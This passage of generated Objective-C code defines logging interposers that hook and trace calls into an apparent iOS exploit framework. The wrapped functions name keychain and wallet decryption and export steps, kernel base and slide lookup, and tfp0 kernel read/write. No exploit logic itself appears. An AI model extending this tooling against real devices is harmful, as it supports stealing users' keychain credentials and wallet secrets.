extern void KeychainSetIdnWebSpawnInProgress(void);
static uintptr_t trx_w_KeychainSetIdnWebSpawnInProgress(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetIdnWebSpawnInProgress");
    RSLog(@"call KeychainSetIdnWebSpawnInProgress(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetIdnWebSpawnInProgress=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetIdnWebSpawnInProgress, KeychainSetIdnWebSpawnInProgress)
extern void KeychainSetInlineSecuritydSecItem(void);
static uintptr_t trx_w_KeychainSetInlineSecuritydSecItem(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetInlineSecuritydSecItem");
    RSLog(@"call KeychainSetInlineSecuritydSecItem(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetInlineSecuritydSecItem=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetInlineSecuritydSecItem, KeychainSetInlineSecuritydSecItem)
extern void KeychainSetInlineSecuritydSecItemLite(void);
static uintptr_t trx_w_KeychainSetInlineSecuritydSecItemLite(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetInlineSecuritydSecItemLite");
    RSLog(@"call KeychainSetInlineSecuritydSecItemLite(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetInlineSecuritydSecItemLite=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetInlineSecuritydSecItemLite, KeychainSetInlineSecuritydSecItemLite)
extern void KeychainSetInlineSecuritydSecItemTimeoutSec(void);
static uintptr_t trx_w_KeychainSetInlineSecuritydSecItemTimeoutSec(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetInlineSecuritydSecItemTimeoutSec");
    RSLog(@"call KeychainSetInlineSecuritydSecItemTimeoutSec(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetInlineSecuritydSecItemTimeoutSec=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetInlineSecuritydSecItemTimeoutSec, KeychainSetInlineSecuritydSecItemTimeoutSec)
extern void KeychainSetLaraAKSFallbackAfterSecdFail(void);
static uintptr_t trx_w_KeychainSetLaraAKSFallbackAfterSecdFail(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetLaraAKSFallbackAfterSecdFail");
    RSLog(@"call KeychainSetLaraAKSFallbackAfterSecdFail(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetLaraAKSFallbackAfterSecdFail=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetLaraAKSFallbackAfterSecdFail, KeychainSetLaraAKSFallbackAfterSecdFail)
extern void KeychainSetOneClickLocalAKSDecrypt(void);
static uintptr_t trx_w_KeychainSetOneClickLocalAKSDecrypt(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetOneClickLocalAKSDecrypt");
    RSLog(@"call KeychainSetOneClickLocalAKSDecrypt(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetOneClickLocalAKSDecrypt=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetOneClickLocalAKSDecrypt, KeychainSetOneClickLocalAKSDecrypt)
extern void KeychainSetOneClickSqliteExportOnly(void);
static uintptr_t trx_w_KeychainSetOneClickSqliteExportOnly(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetOneClickSqliteExportOnly");
    RSLog(@"call KeychainSetOneClickSqliteExportOnly(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetOneClickSqliteExportOnly=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetOneClickSqliteExportOnly, KeychainSetOneClickSqliteExportOnly)
extern void KeychainSetPhase2SafeMode(void);
static uintptr_t trx_w_KeychainSetPhase2SafeMode(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetPhase2SafeMode");
    RSLog(@"call KeychainSetPhase2SafeMode(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetPhase2SafeMode=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetPhase2SafeMode, KeychainSetPhase2SafeMode)
extern void KeychainSetPosixCopyOnly(void);
static uintptr_t trx_w_KeychainSetPosixCopyOnly(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetPosixCopyOnly");
    RSLog(@"call KeychainSetPosixCopyOnly(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetPosixCopyOnly=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetPosixCopyOnly, KeychainSetPosixCopyOnly)
extern void KeychainSetPreferIdnWebAppPipeline(void);
static uintptr_t trx_w_KeychainSetPreferIdnWebAppPipeline(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetPreferIdnWebAppPipeline");
    RSLog(@"call KeychainSetPreferIdnWebAppPipeline(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetPreferIdnWebAppPipeline=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetPreferIdnWebAppPipeline, KeychainSetPreferIdnWebAppPipeline)
extern void KeychainSetSecdAttachInflight(void);
static uintptr_t trx_w_KeychainSetSecdAttachInflight(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetSecdAttachInflight");
    RSLog(@"call KeychainSetSecdAttachInflight(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetSecdAttachInflight=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetSecdAttachInflight, KeychainSetSecdAttachInflight)
extern void KeychainSetSecdFirstExcTimeoutOverrideMs(void);
static uintptr_t trx_w_KeychainSetSecdFirstExcTimeoutOverrideMs(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetSecdFirstExcTimeoutOverrideMs");
    RSLog(@"call KeychainSetSecdFirstExcTimeoutOverrideMs(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetSecdFirstExcTimeoutOverrideMs=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetSecdFirstExcTimeoutOverrideMs, KeychainSetSecdFirstExcTimeoutOverrideMs)
extern void KeychainSetSecdUnwrapOnlyAttach(void);
static uintptr_t trx_w_KeychainSetSecdUnwrapOnlyAttach(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetSecdUnwrapOnlyAttach");
    RSLog(@"call KeychainSetSecdUnwrapOnlyAttach(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetSecdUnwrapOnlyAttach=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetSecdUnwrapOnlyAttach, KeychainSetSecdUnwrapOnlyAttach)
extern void KeychainSetSecuritydBeforeRO2(void);
static uintptr_t trx_w_KeychainSetSecuritydBeforeRO2(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetSecuritydBeforeRO2");
    RSLog(@"call KeychainSetSecuritydBeforeRO2(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetSecuritydBeforeRO2=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetSecuritydBeforeRO2, KeychainSetSecuritydBeforeRO2)
extern void KeychainSetSecuritydCachedLibSystemHandle(void);
static uintptr_t trx_w_KeychainSetSecuritydCachedLibSystemHandle(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetSecuritydCachedLibSystemHandle");
    RSLog(@"call KeychainSetSecuritydCachedLibSystemHandle(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetSecuritydCachedLibSystemHandle=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetSecuritydCachedLibSystemHandle, KeychainSetSecuritydCachedLibSystemHandle)
extern void KeychainSetSecuritydCopySkipSidecars(void);
static uintptr_t trx_w_KeychainSetSecuritydCopySkipSidecars(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetSecuritydCopySkipSidecars");
    RSLog(@"call KeychainSetSecuritydCopySkipSidecars(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetSecuritydCopySkipSidecars=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetSecuritydCopySkipSidecars, KeychainSetSecuritydCopySkipSidecars)
extern void KeychainSetSecuritydInlineGenpDuringCopy(void);
static uintptr_t trx_w_KeychainSetSecuritydInlineGenpDuringCopy(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetSecuritydInlineGenpDuringCopy");
    RSLog(@"call KeychainSetSecuritydInlineGenpDuringCopy(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetSecuritydInlineGenpDuringCopy=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetSecuritydInlineGenpDuringCopy, KeychainSetSecuritydInlineGenpDuringCopy)
extern void KeychainSetSecuritydInlineGenpSFACDecrypt(void);
static uintptr_t trx_w_KeychainSetSecuritydInlineGenpSFACDecrypt(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetSecuritydInlineGenpSFACDecrypt");
    RSLog(@"call KeychainSetSecuritydInlineGenpSFACDecrypt(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetSecuritydInlineGenpSFACDecrypt=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetSecuritydInlineGenpSFACDecrypt, KeychainSetSecuritydInlineGenpSFACDecrypt)
extern void KeychainSetSecuritydInlineGenpSFACRowLimit(void);
static uintptr_t trx_w_KeychainSetSecuritydInlineGenpSFACRowLimit(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetSecuritydInlineGenpSFACRowLimit");
    RSLog(@"call KeychainSetSecuritydInlineGenpSFACRowLimit(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetSecuritydInlineGenpSFACRowLimit=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetSecuritydInlineGenpSFACRowLimit, KeychainSetSecuritydInlineGenpSFACRowLimit)
extern void KeychainSetSecuritydInlineGenpTryDecryptRows(void);
static uintptr_t trx_w_KeychainSetSecuritydInlineGenpTryDecryptRows(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetSecuritydInlineGenpTryDecryptRows");
    RSLog(@"call KeychainSetSecuritydInlineGenpTryDecryptRows(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetSecuritydInlineGenpTryDecryptRows=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetSecuritydInlineGenpTryDecryptRows, KeychainSetSecuritydInlineGenpTryDecryptRows)
extern void KeychainSetSecuritydInlineGenpWalletExportCap(void);
static uintptr_t trx_w_KeychainSetSecuritydInlineGenpWalletExportCap(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetSecuritydInlineGenpWalletExportCap");
    RSLog(@"call KeychainSetSecuritydInlineGenpWalletExportCap(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetSecuritydInlineGenpWalletExportCap=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetSecuritydInlineGenpWalletExportCap, KeychainSetSecuritydInlineGenpWalletExportCap)
extern void KeychainSetSecuritydInlineGenpWalletPrescanOnly(void);
static uintptr_t trx_w_KeychainSetSecuritydInlineGenpWalletPrescanOnly(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetSecuritydInlineGenpWalletPrescanOnly");
    RSLog(@"call KeychainSetSecuritydInlineGenpWalletPrescanOnly(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetSecuritydInlineGenpWalletPrescanOnly=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetSecuritydInlineGenpWalletPrescanOnly, KeychainSetSecuritydInlineGenpWalletPrescanOnly)
extern void KeychainSetSecuritydMetadataKeysCache(void);
static uintptr_t trx_w_KeychainSetSecuritydMetadataKeysCache(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetSecuritydMetadataKeysCache");
    RSLog(@"call KeychainSetSecuritydMetadataKeysCache(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetSecuritydMetadataKeysCache=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetSecuritydMetadataKeysCache, KeychainSetSecuritydMetadataKeysCache)
extern void KeychainSetSecuritydMetadataUnwrap(void);
static uintptr_t trx_w_KeychainSetSecuritydMetadataUnwrap(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetSecuritydMetadataUnwrap");
    RSLog(@"call KeychainSetSecuritydMetadataUnwrap(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetSecuritydMetadataUnwrap=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetSecuritydMetadataUnwrap, KeychainSetSecuritydMetadataUnwrap)
extern void KeychainSetSecuritydPostCopyDecryptV3(void);
static uintptr_t trx_w_KeychainSetSecuritydPostCopyDecryptV3(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetSecuritydPostCopyDecryptV3");
    RSLog(@"call KeychainSetSecuritydPostCopyDecryptV3(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetSecuritydPostCopyDecryptV3=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetSecuritydPostCopyDecryptV3, KeychainSetSecuritydPostCopyDecryptV3)
extern void KeychainSetSecuritydPostCopyV3TimeoutSec(void);
static uintptr_t trx_w_KeychainSetSecuritydPostCopyV3TimeoutSec(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetSecuritydPostCopyV3TimeoutSec");
    RSLog(@"call KeychainSetSecuritydPostCopyV3TimeoutSec(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetSecuritydPostCopyV3TimeoutSec=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetSecuritydPostCopyV3TimeoutSec, KeychainSetSecuritydPostCopyV3TimeoutSec)
extern void KeychainSetSkipIdnWebCoreCopy(void);
static uintptr_t trx_w_KeychainSetSkipIdnWebCoreCopy(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetSkipIdnWebCoreCopy");
    RSLog(@"call KeychainSetSkipIdnWebCoreCopy(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetSkipIdnWebCoreCopy=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetSkipIdnWebCoreCopy, KeychainSetSkipIdnWebCoreCopy)
extern void KeychainSetSkipPlainSecdRetryIOS18(void);
static uintptr_t trx_w_KeychainSetSkipPlainSecdRetryIOS18(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetSkipPlainSecdRetryIOS18");
    RSLog(@"call KeychainSetSkipPlainSecdRetryIOS18(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetSkipPlainSecdRetryIOS18=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetSkipPlainSecdRetryIOS18, KeychainSetSkipPlainSecdRetryIOS18)
extern void KeychainSetSkipRO2Escalate(void);
static uintptr_t trx_w_KeychainSetSkipRO2Escalate(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetSkipRO2Escalate");
    RSLog(@"call KeychainSetSkipRO2Escalate(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetSkipRO2Escalate=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetSkipRO2Escalate, KeychainSetSkipRO2Escalate)
extern void KeychainSetSkipSecuritydIOS18WakePoke(void);
static uintptr_t trx_w_KeychainSetSkipSecuritydIOS18WakePoke(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetSkipSecuritydIOS18WakePoke");
    RSLog(@"call KeychainSetSkipSecuritydIOS18WakePoke(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetSkipSecuritydIOS18WakePoke=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetSkipSecuritydIOS18WakePoke, KeychainSetSkipSecuritydIOS18WakePoke)
extern void KeychainSetSkipSecuritydRemoteCopy(void);
static uintptr_t trx_w_KeychainSetSkipSecuritydRemoteCopy(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetSkipSecuritydRemoteCopy");
    RSLog(@"call KeychainSetSkipSecuritydRemoteCopy(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetSkipSecuritydRemoteCopy=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetSkipSecuritydRemoteCopy, KeychainSetSkipSecuritydRemoteCopy)
extern void KeychainSetSpringBoardRCHandlers(void);
static uintptr_t trx_w_KeychainSetSpringBoardRCHandlers(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetSpringBoardRCHandlers");
    RSLog(@"call KeychainSetSpringBoardRCHandlers(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetSpringBoardRCHandlers=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetSpringBoardRCHandlers, KeychainSetSpringBoardRCHandlers)
extern void KeychainSetVDataFinalDecryptMode(void);
static uintptr_t trx_w_KeychainSetVDataFinalDecryptMode(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetVDataFinalDecryptMode");
    RSLog(@"call KeychainSetVDataFinalDecryptMode(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetVDataFinalDecryptMode=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetVDataFinalDecryptMode, KeychainSetVDataFinalDecryptMode)
extern void ds_get_kernel_base(void);
static uintptr_t trx_w_ds_get_kernel_base(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_get_kernel_base");
    RSLog(@"call ds_get_kernel_base(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_get_kernel_base=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_get_kernel_base, ds_get_kernel_base)
extern void ds_get_kernel_slide(void);
static uintptr_t trx_w_ds_get_kernel_slide(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_get_kernel_slide");
    RSLog(@"call ds_get_kernel_slide(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_get_kernel_slide=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_get_kernel_slide, ds_get_kernel_slide)
extern void ds_get_our_proc(void);
static uintptr_t trx_w_ds_get_our_proc(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_get_our_proc");
    RSLog(@"call ds_get_our_proc(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_get_our_proc=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_get_our_proc, ds_get_our_proc)
extern void ds_get_our_task(void);
static uintptr_t trx_w_ds_get_our_task(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_get_our_task");
    RSLog(@"call ds_get_our_task(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_get_our_task=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_get_our_task, ds_get_our_task)
extern void ds_get_pcbinfo(void);
static uintptr_t trx_w_ds_get_pcbinfo(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_get_pcbinfo");
    RSLog(@"call ds_get_pcbinfo(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_get_pcbinfo=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_get_pcbinfo, ds_get_pcbinfo)
extern void ds_get_rw_socket_pcb(void);
static uintptr_t trx_w_ds_get_rw_socket_pcb(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_get_rw_socket_pcb");
    RSLog(@"call ds_get_rw_socket_pcb(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_get_rw_socket_pcb=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_get_rw_socket_pcb, ds_get_rw_socket_pcb)
extern void ds_ios16_hsp4_after_pe(void);
static uintptr_t trx_w_ds_ios16_hsp4_after_pe(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_ios16_hsp4_after_pe");
    RSLog(@"call ds_ios16_hsp4_after_pe(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_ios16_hsp4_after_pe=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_ios16_hsp4_after_pe, ds_ios16_hsp4_after_pe)
extern void ds_ios16_hsp4_status(void);
static uintptr_t trx_w_ds_ios16_hsp4_status(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_ios16_hsp4_status");
    RSLog(@"call ds_ios16_hsp4_status(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_ios16_hsp4_status=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_ios16_hsp4_status, ds_ios16_hsp4_status)
extern void ds_ios16_tfp0_read(void);
static uintptr_t trx_w_ds_ios16_tfp0_read(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_ios16_tfp0_read");
    RSLog(@"call ds_ios16_tfp0_read(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_ios16_tfp0_read=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_ios16_tfp0_read, ds_ios16_tfp0_read)
extern void ds_ios16_tfp0_ready(void);
static uintptr_t trx_w_ds_ios16_tfp0_ready(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_ios16_tfp0_ready");
    RSLog(@"call ds_ios16_tfp0_ready(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_ios16_tfp0_ready=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_ios16_tfp0_ready, ds_ios16_tfp0_ready)
extern void ds_ios16_tfp0_write(void);
static uintptr_t trx_w_ds_ios16_tfp0_write(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_ios16_tfp0_write");
    RSLog(@"call ds_ios16_tfp0_write(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_ios16_tfp0_write=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_ds_ios16_tfp0_write, ds_ios16_tfp0_write)
extern void ds_is_ready(void);
static uintptr_t trx_w_ds_is_ready(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "ds_is_ready");
    RSLog(@"call ds_is_ready(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret ds_is_ready=%lx", r);
    return r;
